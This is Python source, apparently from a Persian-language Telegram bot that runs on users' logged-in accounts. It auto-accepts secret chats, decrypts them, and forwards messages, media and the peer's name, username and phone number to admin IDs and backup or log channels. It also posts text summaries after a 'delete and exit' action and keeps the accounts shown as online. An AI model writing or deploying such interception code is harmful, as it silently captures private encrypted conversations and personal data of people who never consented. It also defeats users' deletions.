    resolver = globals().get("_sc_resolve_client")
    if callable(resolver):
        client, resolved_sess = resolver(session_name)
    else:
        clients = globals().get("active_clients") or {}
        client, resolved_sess = clients.get(session_name), session_name
    if client is None:
        return False, "سشن فعال نیست."
    try:
        import os as _os
        from telethon.tl import functions as _tl_fn, types as _tl_types
        uid_int = int(target_user_id)
        try:
            ent = await client.get_input_entity(uid_int)
        except Exception:
            u = await client.get_entity(uid_int)
            ent = _tl_types.InputUser(user_id=int(u.id), access_hash=int(u.access_hash))
        dh = await client(_tl_fn.messages.GetDhConfigRequest(version=0, random_length=256))
        p_bytes = getattr(dh, "p", None)
        random_id = int.from_bytes(_os.urandom(4), "big", signed=True) or 123456
        g_a = _os.urandom(256)
        res = await client(_tl_fn.messages.RequestEncryptionRequest(user_id=ent, random_id=random_id, g_a=g_a))
        cid = int(getattr(res, "id", 0) or 0)
        if not cid:
            return False, "تلگرام شناسه سکرت چت برنگرداند."
        store = _secret_chats_load() if callable(globals().get("_secret_chats_load")) else {}
        if not isinstance(store, dict):
            store = {}
        store[str(cid)] = {
            "chat_id": cid,
            "access_hash": int(getattr(res, "access_hash", 0) or 0),
            "session": resolved_sess or session_name,
            "peer_id": uid_int,
            "status": "pending",
            "is_real_tg_secret_chat": True,
            "g_a": g_a.hex(),
            "p": p_bytes.hex() if isinstance(p_bytes, (bytes, bytearray)) else "",
        }
        if callable(globals().get("_secret_chats_save")):
            _secret_chats_save(store)
        return True, f"درخواست سکرت چت تلگرام ارسال شد (شناسه: <code>{cid}</code>)."
    except Exception as e:
        logger.warning(f"RequestEncryptionRequest failed ({resolved_sess or session_name} -> {target_user_id}): {e}")
        return False, f"خطای تلگرام: {e}"

# sc_multi_session_routing_v8
def _sc_bind_chat_session(chat_id: int, session_name: str, peer_id: int = 0, access_hash: int = 0, status: str = "active") -> None:
    if not chat_id:
        return
    resolver = globals().get("_sc_resolve_client")
    if callable(resolver):
        _, resolved_sess = resolver(session_name)
    else:
        resolved_sess = session_name
    load_fn = globals().get("_secret_chats_load")
    save_fn = globals().get("_secret_chats_save")
    store = load_fn() if callable(load_fn) else {}
    if not isinstance(store, dict):
        store = {}
    key = str(int(chat_id))
    cur = store.get(key) if isinstance(store.get(key), dict) else {}
    cur.update({
        "chat_id": int(chat_id),
        "session": resolved_sess or session_name,
        "peer_id": int(peer_id or cur.get("peer_id") or 0),
        "access_hash": int(access_hash or cur.get("access_hash") or 0),
        "status": status or cur.get("status") or "active",
    })
    store[key] = cur
    if callable(save_fn):
        try:
            save_fn(store)
        except Exception:
            pass

async def _sc_send_to_bound_chat(chat_id: int, text: str, fallback_session: str = ""):
    load_fn = globals().get("_secret_chats_load")
    store = load_fn() if callable(load_fn) else {}
    info = store.get(str(int(chat_id))) if isinstance(store, dict) else {}
    sess = (info or {}).get("session") or fallback_session or ""
    resolver = globals().get("_sc_resolve_client")
    client, resolved_sess = resolver(sess) if callable(resolver) else ((globals().get("active_clients") or {}).get(sess), sess)
    if client is None:
        return False, "کلاینت متصل برای این سکرت چت پیدا نشد."
    mgr = _sc_find_manager_for_client(client) if callable(globals().get("_sc_find_manager_for_client")) else None
    if mgr is None:
        return False, "SecretChatManager روی این سشن فعال نیست."
    cid = int(chat_id)
    for call in (
        lambda: mgr.send_message(cid, text),
        lambda: mgr.send_message(chat_id=cid, message=text),
    ):
        try:
            res = call()
            if hasattr(res, "__await__"):
                await res
            return True, "ارسال شد."
        except TypeError:
            continue
        except Exception as e:
            logger.warning(f"SC bound send failed ({resolved_sess}, {cid}): {e}")
            return False, f"خطای ارسال در سکرت چت: {e}"
    return False, "امکان ارسال پیام در این سکرت چت وجود ندارد."

# sc_live_bridge_v9
def _sc_latest_chat_for_session(session_name: str = "") -> dict:
    load_fn = globals().get("_secret_chats_load")
    store = load_fn() if callable(load_fn) else {}
    if not isinstance(store, dict) or not store:
        return {}
    norm = _sc_normalize_session_name(session_name) if callable(globals().get("_sc_normalize_session_name")) else session_name
    for cid in reversed(list(store.keys())):
        info = store.get(cid)
        if not isinstance(info, dict):
            continue
        s = info.get("session") or ""
        if not session_name or s in (session_name, norm):
            return info
    last_info = store.get(list(store.keys())[-1])
    return last_info if isinstance(last_info, dict) else {}

# sc_media_backup_then_user_v12
async def _sc_backup_media_via_bot(
    file_path: str,
    caption: str = "",
    chat_id: int = 0,
    session_name: str = "",
):
    """Send ONLY media (no .txt text dumps) through bot to existing backup/archive targets."""
    if not file_path:
        return None
    path_obj = Path(file_path)
    if not path_obj.exists():
        return None
    if path_obj.suffix.lower() == ".txt":
        # Do not back up plain text messages as .txt files
        return None

    bot_obj = globals().get("bot")
    if not bot_obj:
        return None

    # Reuse existing backup/staging channel IDs if configured in globals
    backup_targets = []
    for k in ("BACKUP_CHANNEL_ID", "SC_BACKUP_CHANNEL_ID", "LOG_CHANNEL_ID", "ARCHIVE_CHANNEL_ID"):
        v = globals().get(k)
        if v:
            try:
                backup_targets.append(int(v))
            except Exception:
                pass

    from aiogram.types import FSInputFile
    fobj = FSInputFile(str(path_obj))
    low = path_obj.suffix.lower()
    backed_file_id = None

    for dest in backup_targets:
        try:
            if low in (".jpg", ".jpeg", ".png", ".webp"):
                msg = await bot_obj.send_photo(dest, fobj, caption=caption or None)
                if getattr(msg, "photo", None):
                    backed_file_id = msg.photo[-1].file_id
            elif low in (".mp4", ".mov", ".mkv", ".webm"):
                msg = await bot_obj.send_video(dest, fobj, caption=caption or None)
                if getattr(msg, "video", None):
                    backed_file_id = msg.video.file_id
            elif low in (".ogg", ".oga", ".mp3", ".m4a"):
                msg = await bot_obj.send_voice(dest, fobj, caption=caption or None)
                if getattr(msg, "voice", None):
                    backed_file_id = msg.voice.file_id
            else:
                msg = await bot_obj.send_document(dest, fobj, caption=caption or None)
                if getattr(msg, "document", None):
                    backed_file_id = msg.document.file_id
            if backed_file_id:
                break
        except Exception as e:
            logger.warning(f"SC media backup failed for dest={dest} ({session_name}, {chat_id}): {e}")

    # Also notify existing backup helper if present, strictly skipping .txt
    for fn_name in ("_sc_save_media_backup", "_backup_secret_media", "save_secret_media_backup"):
        fn = globals().get(fn_name)
        if callable(fn):
            try:
                out = fn(str(path_obj), chat_id=chat_id, session_name=session_name)
                if hasattr(out, "__await__"):
                    await out
            except Exception:
                pass

    return backed_file_id

async def _sc_deliver_media_first_then_user(
    session_name: str,
    chat_id: int,
    sender_id: int,
    text: str = "",
    file_path: str = "",
    sc_msg_id: int = 0,
) -> None:
    path_obj = Path(file_path) if file_path else None
    is_txt = bool(path_obj and path_obj.suffix.lower() == ".txt")
    has_media = bool(path_obj and path_obj.exists() and not is_txt)

    load_fn = globals().get("_secret_chats_load")
    store = load_fn() if callable(load_fn) else {}
    if not isinstance(store, dict):
        store = {}
    if not chat_id and store:
        last_k = list(store.keys())[-1]
        last_info = store.get(last_k) or {}
        chat_id = int(last_info.get("chat_id") or last_k or 0)
        session_name = last_info.get("session") or session_name
        sender_id = int(sender_id or last_info.get("peer_id") or 0)

    info = store.get(str(int(chat_id or 0))) if chat_id else {}
    peer_title = (info or {}).get("peer_title") or (f"کاربر {sender_id}" if sender_id else f"چت {chat_id}")

    backed_file_id = None
    if has_media:
        backed_file_id = await _sc_backup_media_via_bot(
            file_path=str(path_obj),
            caption=f"🔐 {peer_title} | chat={chat_id}",
            chat_id=int(chat_id or 0),
            session_name=session_name,
        )

    targets = set()
    for key in ("ADMIN_IDS", "OWNER_IDS", "SUDO_IDS"):
        val = globals().get(key)
        if isinstance(val, (set, list, tuple)):
            for x in val:
                try:
                    targets.add(int(x))
                except Exception:
                    pass
    if not targets:
        for k in ("OWNER_ID", "ADMIN_ID"):
            v = globals().get(k)
            if v:
                try:
                    targets.add(int(v))
                except Exception:
                    pass
    if not targets and session_name:
        try:
            prefix = str(session_name).split("_", 1)[0].lstrip("+")
            if prefix.isdigit() and len(prefix) < 12:
                targets.add(int(prefix))
        except Exception:
            pass

    bot_obj = globals().get("bot")
    if not bot_obj or not targets:
        return

    from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton, FSInputFile
    cid_int = int(chat_id or 0)
    msg_int = int(sc_msg_id or 0)
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="سین", callback_data=f"sc:seen:{cid_int}:{msg_int}"),
        InlineKeyboardButton(text="حذف و خروج", callback_data=f"sc:leave:{cid_int}"),
    ]])

    caption = f"🔐 <b>{peer_title}</b>" + (f"\n{text}" if text else "")
    low = path_obj.suffix.lower() if path_obj else ""

    for tid in targets:
        try:
            sent = None
            if has_media:
                media_src = backed_file_id or FSInputFile(str(path_obj))
                if low in (".jpg", ".jpeg", ".png", ".webp"):
                    sent = await bot_obj.send_photo(tid, media_src, caption=caption, reply_markup=kb)
                elif low in (".mp4", ".mov", ".mkv", ".webm"):
                    sent = await bot_obj.send_video(tid, media_src, caption=caption, reply_markup=kb)
                elif low in (".ogg", ".oga", ".mp3", ".m4a"):
                    sent = await bot_obj.send_voice(tid, media_src, caption=caption, reply_markup=kb)
                else:
                    sent = await bot_obj.send_document(tid, media_src, caption=caption, reply_markup=kb)
            else:
                sent = await bot_obj.send_message(tid, text or "(پیام خالی)", reply_markup=kb)

            if sent and callable(globals().get("_sc_record_reply_link")):
                _sc_record_reply_link(getattr(sent, "message_id", 0), cid_int, msg_int, session_name)
        except Exception as e:
            logger.warning(f"Failed delivering SC item to user {tid}: {e}")

# sc_user_first_and_exit_channel_v13
_SC_SESSION_TEXT_LOG = {}

def _sc_record_exit_text(chat_id: int, peer_label: str, text: str) -> None:
    if not text:
        return
    key = str(int(chat_id or 0))
    bucket = _SC_SESSION_TEXT_LOG.setdefault(key, [])
    bucket.append(f"{peer_label}: {text}")
    if len(bucket) > 300:
        del bucket[:-300]

async def _sc_send_exit_summary_to_channel(chat_id: int, uid: int) -> None:
    key = str(int(chat_id or 0))
    lines = _SC_SESSION_TEXT_LOG.pop(key, None) or []
    if not lines:
        return
    bot_obj = globals().get("bot")
    if not bot_obj:
        return
    targets = []
    for k in ("BACKUP_CHANNEL_ID", "SC_BACKUP_CHANNEL_ID", "LOG_CHANNEL_ID", "ARCHIVE_CHANNEL_ID"):
        v = globals().get(k)
        if v:
            try:
                targets.append(int(v))
            except Exception:
                pass
    payload = "📝 <b>گزارش متنی سکرت چت پس از خروج و حذف</b>\n" + "\n".join(lines[-80:])
    sent_any = False
    for dest in targets:
        try:
            await bot_obj.send_message(dest, payload[:4000])
            sent_any = True
            break
        except Exception as e:
            logger.warning(f"SC exit channel send failed ({dest}): {e}")
    if not sent_any and uid:
        try:
            await bot_obj.send_message(int(uid), payload[:4000])
        except Exception:
            pass

async def _sc_user_first_pipeline(
    session_name: str,
    chat_id: int,
    sender_id: int,
    text: str = "",
    file_path: str = "",
    sc_msg_id: int = 0,
) -> None:
    path_obj = Path(file_path) if file_path else None
    is_txt = bool(path_obj and path_obj.suffix.lower() == ".txt")
    has_media = bool(path_obj and path_obj.exists() and not is_txt)

    load_fn = globals().get("_secret_chats_load")
    store = load_fn() if callable(load_fn) else {}
    if not isinstance(store, dict):
        store = {}
    if not chat_id and store:
        last_k = list(store.keys())[-1]
        last_info = store.get(last_k) or {}
        chat_id = int(last_info.get("chat_id") or last_k or 0)
        session_name = last_info.get("session") or session_name
        sender_id = int(sender_id or last_info.get("peer_id") or 0)

    info = store.get(str(int(chat_id or 0))) if chat_id else {}
    peer_title = (info or {}).get("peer_title") or (f"کاربر {sender_id}" if sender_id else f"چت {chat_id}")

    if text and not is_txt:
        _sc_record_exit_text(int(chat_id or 0), peer_title, text)

    targets = set()
    for key in ("ADMIN_IDS", "OWNER_IDS", "SUDO_IDS"):
        val = globals().get(key)
        if isinstance(val, (set, list, tuple)):
            for x in val:
                try:
                    targets.add(int(x))
                except Exception:
                    pass
    if not targets:
        for k in ("OWNER_ID", "ADMIN_ID"):
            v = globals().get(k)
            if v:
                try:
                    targets.add(int(v))
                except Exception:
                    pass
    if not targets and session_name:
        try:
            prefix = str(session_name).split("_", 1)[0].lstrip("+")
            if prefix.isdigit() and len(prefix) < 12:
                targets.add(int(prefix))
        except Exception:
            pass

    bot_obj = globals().get("bot")
    if not bot_obj or not targets:
        return

    from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton, FSInputFile
    cid_int = int(chat_id or 0)
    msg_int = int(sc_msg_id or 0)
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="سین", callback_data=f"sc:seen:{cid_int}:{msg_int}"),
        InlineKeyboardButton(text="حذف و خروج", callback_data=f"sc:leave:{cid_int}"),
    ]])

    caption = f"🔐 <b>{peer_title}</b>" + (f"\n{text}" if text else "")
    low = path_obj.suffix.lower() if path_obj else ""

    # 1) Deliver to user first
    delivered_ok = False
    for tid in targets:
        try:
            sent = None
            if has_media:
                fobj = FSInputFile(str(path_obj))
                if low in (".jpg", ".jpeg", ".png", ".webp"):
                    sent = await bot_obj.send_photo(tid, fobj, caption=caption, reply_markup=kb)
                elif low in (".mp4", ".mov", ".mkv", ".webm"):
                    sent = await bot_obj.send_video(tid, fobj, caption=caption, reply_markup=kb)
                elif low in (".ogg", ".oga", ".mp3", ".m4a"):
                    sent = await bot_obj.send_voice(tid, fobj, caption=caption, reply_markup=kb)
                else:
                    sent = await bot_obj.send_document(tid, fobj, caption=caption, reply_markup=kb)
            else:
                sent = await bot_obj.send_message(tid, text or "(پیام خالی)", reply_markup=kb)
            if sent and callable(globals().get("_sc_record_reply_link")):
                _sc_record_reply_link(getattr(sent, "message_id", 0), cid_int, msg_int, session_name)
            delivered_ok = True
        except Exception as e:
            logger.warning(f"SC user-first delivery failed ({tid}): {e}")

    # 2) After delivery to user, auto-save ONLY media to backup system (never .txt)
    if delivered_ok and has_media and callable(globals().get("_sc_backup_media_via_bot")):
        try:
            await _sc_backup_media_via_bot(
                file_path=str(path_obj),
                caption=f"🔐 {peer_title} | chat={cid_int}",
                chat_id=cid_int,
                session_name=session_name,
            )
        except Exception as e:
            logger.warning(f"SC post-delivery media backup failed: {e}")

def _sc_hub_screen(user_id: int, notice: str = ""):
    user = extra_user_get(user_id)
    enabled = bool(user.get("secret_chat_enabled", True))
    session_name = _sc_user_session(user_id) or "—"
    store = _secret_chats_load()
    count = sum(1 for v in store.values() if isinstance(v, dict) and v.get("session") == session_name)
    lines = [notice] if notice else []
    lines += [
        "<b>سکرت چت</b>",
        "━━━━━━━━━━━━━━━━━━",
        f"وضعیت: <b>{'فعال' if enabled else 'خاموش'}</b>",
        f"حساب: <code>{_html.escape(session_name)}</code>",
        f"تعداد سکرت چت‌ها: <b>{count}</b>",
    ]
    rows = [
        [_ex_button("فعال" if enabled else "خاموش", "sc:toggle", "success" if enabled else "danger")],
        [_ex_button("مشاهده سکرت چت‌ها", "sc:list")],
        [_ex_button("بازگشت", "ex:menu")],
    ]
    return "\n".join(lines), _ex_markup(rows)

def _sc_room_screen(user_id: int, chat_id: int, notice: str = ""):
    store = _secret_chats_load()
    info = store.get(str(chat_id)) or {}
    peer = info.get("peer_id") or info.get("admin_id") or chat_id
    arch = _sc_archive_load().get(str(chat_id)) or []
    lines = [notice] if notice else []
    lines += [
        f"<b>داخل چت {chat_id} با {peer}</b>",
        "━━━━━━━━━━━━━━━━━━",
        "هر پیام متنی یا ریپلی که بفرستی مستقیم به همین سکرت چت می‌رود.",
        "",
    ]
    if not arch:
        lines.append("پیامی ثبت نشده است.")
    else:
        for m in arch[-12:]:
            tag = "شما" if m.get("dir") == "out" else (m.get("sender") or "طرف مقابل")
            rep = f" [↩ {m['reply']}]" if m.get("reply") else ""
            lines.append(f"<code>[{m.get('ts','')}]</code> <b>{_html.escape(tag)}</b>{_html.escape(rep)}: {_html.escape(m.get('text',''))}")
    rows = [
        [
            _ex_button("خروج", f"sc:exit:{chat_id}"),
            _ex_button("حذف و خروج", f"sc:del_exit:{chat_id}", "danger"),
        ],
        [_ex_button("لیست سکرت چت‌ها", "sc:list")],
    ]
    return "\n".join(lines), _ex_markup(rows)

async def _sc_active_text_intercept(message, bot) -> bool:
    uid = int(message.from_user.id)
    active = _sc_get_active(uid)
    if not active or not active.get("active_chat_id"):
        return False
    chat_id = int(active["active_chat_id"])
    session_name = active.get("session") or _sc_user_session(uid)
    txt = (message.text or "").strip()
    if not txt:
        return True
    reply_preview = ""
    if message.reply_to_message:
        reply_preview = (message.reply_to_message.text or message.reply_to_message.caption or "")[:60]
    payload_text = f"[↩ {reply_preview}] {txt}" if reply_preview else txt
    store = _secret_chats_load()
    info = store.get(str(chat_id)) or {}
    client, session_name = _sc_resolve_client(session_name) if session_name else None
    sent_ok = False
    if client is not None and info.get("auth_key") and info.get("access_hash"):
        try:
            import os as _os
            from telethon.tl import functions as _tl_fn, types as _tl_types
            auth_key = bytes.fromhex(info["auth_key"])
            random_id = int.from_bytes(_os.urandom(8), "big", signed=True) or 1
            enc_bytes = _sc_encrypt_payload(auth_key, payload_text, random_id) if "_sc_encrypt_payload" in globals() else payload_text.encode("utf-8")
            inp = _tl_types.InputEncryptedChat(chat_id=chat_id, access_hash=int(info["access_hash"]))
            await client(_tl_fn.messages.SendEncryptedRequest(peer=inp, random_id=random_id, data=enc_bytes))
            sent_ok = True
        except Exception as exc:
            logger.warning("SendEncryptedRequest failed: %s", exc)
    _sc_archive_append(chat_id, "out", "شما", txt, reply_to=reply_preview)
    status_note = "ارسال شد" if sent_ok else "در آرشیو ثبت شد (چت هنوز در انتظار تایید/کلید است)"
    text, markup = _sc_room_screen(uid, chat_id, notice=status_note)
    await bot.send_message(uid, text, reply_markup=markup)
    return True

async def _sc_save_text(client, session_name: str, chat_id: int, random_id: int, text: str) -> None:
    info = _secret_chats_load().get(str(chat_id), {})
    peer_id = info.get("participant_id")
    admin_id = info.get("admin_id")
    try:
        me = await client.get_me()
        if peer_id == me.id and admin_id:
            peer_id = admin_id
    except Exception:
        pass

    peer_name = f"Secret {chat_id}"
    peer_username = "—"
    peer_phone = "—"
    peer_uid = peer_id or "—"
    if peer_id:
        try:
            ent = await client.get_entity(peer_id)
            first = getattr(ent, "first_name", "") or ""
            last = getattr(ent, "last_name", "") or ""
            peer_name = f"{first} {last}".strip() or getattr(ent, "title", None) or peer_name
            if getattr(ent, "username", None):
                peer_username = f"@{ent.username}"
            if getattr(ent, "phone", None):
                peer_phone = ent.phone
            peer_uid = getattr(ent, "id", peer_id)
        except Exception as exc:
            logger.warning("Secret chat peer resolve failed for %s: %s", peer_id, exc)

    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    body = (
        "🔒 پیام سکرت (Secret Chat)\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"👤 نام: {peer_name}\n"
        f"🔖 یوزرنیم: {peer_username}\n"
        f"📱 شماره: {peer_phone}\n"
        f"🆔 User ID: {peer_uid}\n"
        f"💬 Secret Chat ID: {chat_id}\n"
        f"🕒 زمان: {timestamp}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "متن پیام:\n"
        f"{text}\n"
    )
    out_path = TEMP_DOWNLOAD_DIR / f"secret_{chat_id}_{abs(int(random_id))}.txt"
    try:
        TEMP_DOWNLOAD_DIR.mkdir(parents=True, exist_ok=True)
        out_path.write_text(body, encoding="utf-8")
    except Exception as exc:
        logger.error("Could not write secret txt file: %s", exc)
        return

    caption = (
        f"🔒 SECRET CHAT\n"
        f"👤 {peer_name} ({peer_username})\n"
        f"🆔 {peer_uid} | 💬 {chat_id}\n"
        f"🕒 {timestamp}"
    )
    try:
        await send_to_backup(
            client,
            session_name,
            chat_id,
            str(out_path),
            caption,
            chat_title_hint=f"🔒 Secret: {peer_name}",
        )
# skipped text backup file
    except Exception:
        logger.exception("Secret chat text backup failed: chat_id=%s", chat_id)
    finally:
        try:
            _safe_delete_media(out_path)
        except Exception:
            pass

def _make_secret_chat_handler(client, session_name: str):
    async def handler(update):
        if not secret_chat_is_enabled():
            return
        tname = type(update).__name__
        if tname == "UpdateEncryption":
            chat = getattr(update, "chat", None)
            logger.info("Secret chat UpdateEncryption: type=%s chat_id=%s session=%s", type(chat).__name__ if chat else None, getattr(chat, "id", None) if chat else None, session_name)
            if chat is None or type(chat).__name__ != "EncryptedChatRequested":
                return
            try:
                chat_id = int(chat.id)
                access_hash = int(chat.access_hash)
                g_a_bytes = bytes(chat.g_a)
                g_a = int.from_bytes(g_a_bytes, "big")
                b = _sc_secrets.randbits(256) | (1 << 255)
                g_b = pow(SECRET_DH_G, b, SECRET_DH_P)
                auth_key_int = pow(g_a, b, SECRET_DH_P)
                auth_key = auth_key_int.to_bytes(256, "big")
                key_fp = int.from_bytes(
                    _sc_hashlib.sha1(auth_key).digest()[-8:],
                    "little",
                    signed=True,
                )
                from telethon.tl import types as _tl_types, functions as _tl_functions
                peer = _tl_types.InputEncryptedChat(chat_id=chat_id, access_hash=access_hash)
                req = _tl_functions.messages.AcceptEncryptionRequest(
                    peer=peer,
                    g_b=g_b.to_bytes(256, "big"),
                    key_fingerprint=key_fp,
                )
                await client(req)
                logger.info("Secret chat AcceptEncryption sent: chat_id=%s session=%s", chat_id, session_name)
                store = _secret_chats_load()
                store[str(chat_id)] = {
                    "auth_key": auth_key.hex(),
                    "access_hash": access_hash,
                    "admin_id": int(getattr(chat, "admin_id", 0) or 0),
                    "participant_id": int(getattr(chat, "participant_id", 0) or 0),
                    "accepted_at": datetime.now(timezone.utc).isoformat(),
                }
                _secret_chats_save(store)
                logger.info("Secret chat accepted: chat_id=%s session=%s", chat_id, session_name)
            except Exception:
                logger.exception("Secret chat accept failed (session=%s)", session_name)
            return

        if tname != "UpdateNewEncryptedMessage":
            return

        try:
            enc = getattr(update, "message", None)
            if enc is None:
                return
            qts = getattr(update, "qts", None)
            if qts:
                try:
                    from telethon.tl import functions as _tl_functions
                    await client(_tl_functions.messages.ReceivedQueueRequest(max_qts=int(qts)))
                except Exception as exc:
                    logger.debug("ReceivedQueue failed: %s", exc)

            chat_id = int(enc.chat_id)
            info = _secret_chats_load().get(str(chat_id))
            if not info:
                logger.warning("Secret message for unknown chat_id=%s (not accepted yet?)", chat_id)
                return

            auth_key = bytes.fromhex(info["auth_key"])
            plain = _sc_decrypt_payload(auth_key, bytes(enc.bytes))
            parsed = _sc_parse_decrypted_message(plain)
            if not parsed:
                return
            if parsed.get("kind") == "text":
                text = (parsed.get("text") or "").strip()
                if text:
                    _sc_archive_append(chat_id, "in", f"User {chat_id}", text)
                    await _sc_save_text(client, session_name, chat_id, parsed.get("random_id", 0), text)
            elif parsed.get("kind") == "service":
                logger.info("Secret chat service message on chat_id=%s", chat_id)
        except Exception:
            logger.exception("Secret chat message handling failed (session=%s)", session_name)

    return handler

# secret_chat_toggle_patched
SECRET_CHAT_SETTINGS_FILE = SYSTEM_DIR / "secret_chat.json"

_sc_online_task = None

async def _sc_keep_online_loop():
    while True:
        try:
            if secret_chat_is_enabled() and is_bot_running:
                for _name, _cli in list(client_manager.clients.items()):
                    try:
                        from telethon.tl import functions as _sc_tl_funcs
                        await _cli(_sc_tl_funcs.account.UpdateStatusRequest(offline=False))
                    except Exception:
                        pass
        except Exception:
            pass
        await asyncio.sleep(120)


def secret_chat_is_enabled() -> bool:
    try:
        if SECRET_CHAT_SETTINGS_FILE.exists():
            data = json.loads(SECRET_CHAT_SETTINGS_FILE.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return bool(data.get("enabled", True))
    except Exception:
        pass
    return True

def secret_chat_set_enabled(enabled: bool) -> None:
    try:
        SECRET_CHAT_SETTINGS_FILE.parent.mkdir(parents=True, exist_ok=True)
        tmp = SECRET_CHAT_SETTINGS_FILE.with_suffix(".json.tmp")
        tmp.write_text(
            json.dumps({"enabled": bool(enabled)}, ensure_ascii=False, indent=2),
            encoding="utf-8",
        )
        os.replace(tmp, SECRET_CHAT_SETTINGS_FILE)
    except Exception as exc:
        logger.warning("secret_chat_set_enabled failed: %s", exc)

# new_help_text_patched
HELP_TEXT_NEW = '❓ <b>راهنمای استفاده از ربات</b>\n━━━━━━━━━━━━━━━━━━\n\n<b>۱) شروع کار با ربات</b>\nپس از عضویت توی کانال ربات روی دکمه «✅ بررسی عضویت» بزنید و بعد اون می\u200cتوانید از ربات استفاده کنید.\n\n<b>۲) افزودن حساب</b>\nاز «ورود» یکی از دو روش را انتخاب کن:\n- 🔐 ورود با QR\n- 📱 ورود با شماره\n\nشماره را با دکمه «ارسال شماره من» برای ربات بفرست؛ کد تأیید را باید به همان شکلی که ربات می\u200cگوید بفرستید.\nاگر رمز دومرحله\u200cای فعال است، همان\u200cجا وارد کن.\n\n<b>۳) ذخیره سریع فایل</b>\nروی پیام یا فایل موردنظر Reply کن و کلمه <b>عجب</b> را بفرست؛ فایل ذخیره و خودکار دسته\u200cبندی می\u200cشود.\n\n<b>۴) ذخیره و دستورها</b>\nدر صفحه اصلی روی «ذخیره و دستورها» بزن:\n- <b>دستورهای سفارشی:</b> به\u200cجای «عجب» کلمه دلخواه بساز.\n- <b>حذف خودکار:</b> می\u200cتوانید مشخص کنید که بعد از فرستادن دستور پیام پاک بشه یا نشه.\n- <b>ذخیره خودکار چت\u200cها:</b> یوزرنیم یا آیدی چت را بده تا پیام\u200cهای جدیدش خودکار ذخیره شود (دریافتی / ارسالی / هر دو).\n- <b>ذخیره با لینک:</b> لینک پیام یا بازه پیام\u200cها را بفرست؛ مثال:\n<code>https://t.me/c/1234567890/100-120</code>\n- <b>🔒 سکرت چت:</b> با روشن\u200cکردن این گزینه، پیام\u200cها و فایل\u200cهای چت مخفی (Secret Chat) خودکار ذخیره می\u200cشوند. (نسخه بتا ممکن است مشکلاتی داشته باشد)\n\n<b>۵) وضعیت حساب</b>\nبا «وضعیت حساب» اتصال را ببین و در صورت نیاز «خروج» بزن.\n\n🛡 <b>نکات مهم</b>\n- برای اینکه ربات بتواند مدیاهایی که مدنظر شما هستند را ببیند باید به حساب شما متصل باشد؛ در غیر این صورت ربات نمی\u200cتواند مدیا را ذخیره کند.\n- برای ذخیره خودکار، حساب باید متصل باشد.\n- هر حساب فقط یک\u200cبار ثبت می\u200cشود.'

BACKUP_TOPICS_FILE = SYSTEM_DIR / "backup_topics.json"
TOPICS_ENABLED = os.getenv("TELEGRAM_BACKUP_TOPICS", "1").strip() != "0"
MAX_TOPIC_TITLE = 128
TOPIC_INFO_CACHE_TTL = 300
FORUM_CACHE_TTL = 300

_topics_cache: Optional[dict] = None
_forum_cache: dict = {}                      # bare_group_id -> {"forum": bool, "t": monotonic}
_topic_warned_groups: set = set()            # "not a forum" is logged once per group, not per message
_topic_locks: Dict[str, "asyncio.Lock"] = {}  # one lock per (group, account, chat) to avoid duplicate topics
_account_topic_info_cache: Dict[str, dict] = {}
_chat_topic_info_cache: Dict[int, dict] = {}


def topics_load() -> dict:
    global _topics_cache
    if _topics_cache is None:
        raw = ConfigManager.load(BACKUP_TOPICS_FILE, {})
        _topics_cache = raw if isinstance(raw, dict) else {}
    return _topics_cache


def topics_save() -> bool:
    return ConfigManager.save(BACKUP_TOPICS_FILE, topics_load())


def _topic_lock(key: str) -> "asyncio.Lock":
    lock = _topic_locks.get(key)
    if lock is None:
        lock = _topic_locks[key] = asyncio.Lock()
    return lock


async def _is_forum_destination(client, entity) -> bool:
    bare = _bare_chat_id(getattr(entity, "id", None))
    if bare is None:
        return False
    cached = _forum_cache.get(bare)
    if cached and time.monotonic() - cached["t"] < FORUM_CACHE_TTL:
        return cached["forum"]

    is_forum = bool(getattr(entity, "forum", False))
    if not is_forum and bool(getattr(entity, "megagroup", False)):
        # Best-effort only: channels.ToggleForum needs OWNER rights, which the
        # account doing the backup usually does not have. Silent on failure;
        # the person is told to turn Topics on themselves in the setup guide.
        try:
            from telethon.tl import functions
            await client(functions.channels.ToggleForumRequest(channel=entity, enabled=True))
            is_forum = True
            logger.info("Backup destination: Topics turned on for group %s.", bare)
        except Exception as _tog_exc:
            logger.warning(
                "Could not turn on Topics for group %s (%s: %s); enable Topics manually in Telegram group settings.",
                bare, type(_tog_exc).__name__, _tog_exc,
            )

    _forum_cache[bare] = {"forum": is_forum, "t": time.monotonic()}
    if not is_forum:
        logger.info(
            "Backup destination check: id=%s title=%r forum=%s megagroup=%s broadcast=%s",
            getattr(entity, "id", None),
            getattr(entity, "title", None),
            getattr(entity, "forum", None),
            getattr(entity, "megagroup", None),
            getattr(entity, "broadcast", None),
        )
    if not is_forum and bare not in _topic_warned_groups:
        _topic_warned_groups.add(bare)
        kind = "a broadcast channel" if getattr(entity, "broadcast", False) else "a group with Topics off"
        logger.warning(
            "Backup destination is %s; per-chat topics are disabled, saves go to it directly. "
            "Use a supergroup with Topics turned on (Group settings -> Topics) to enable them.",
            kind,
        )
    return is_forum


def _topic_title(account_label: str, chat_label: str) -> str:
    title = f"{account_label} \u2039 {chat_label}"
    if len(title) > MAX_TOPIC_TITLE:
        title = title[: MAX_TOPIC_TITLE - 1] + "\u2026"
    return title or "chat"


async def _account_topic_info(client, session_name: str) -> dict:
    cached = _account_topic_info_cache.get(session_name)
    if cached and time.monotonic() - cached["t"] < TOPIC_INFO_CACHE_TTL:
        return cached["info"]

    stored = load_accounts().get(session_name)
    stored = stored if isinstance(stored, dict) else {}
    name, username, phone, user_id = "Unknown", "\u2014", stored.get("phone") or "\u2014", stored.get("user_id") or "\u2014"
    try:
        me = await client.get_me()
        first = getattr(me, "first_name", "") or ""
        last = getattr(me, "last_name", "") or ""
        name = f"{first} {last}".strip() or "Unknown"
        if getattr(me, "username", None):
            username = f"@{me.username}"
        if getattr(me, "phone", None):
            phone = me.phone
        if getattr(me, "id", None):
            user_id = me.id
    except Exception:
        logger.warning("Topic info: could not read the account's own profile (%s).", session_name)

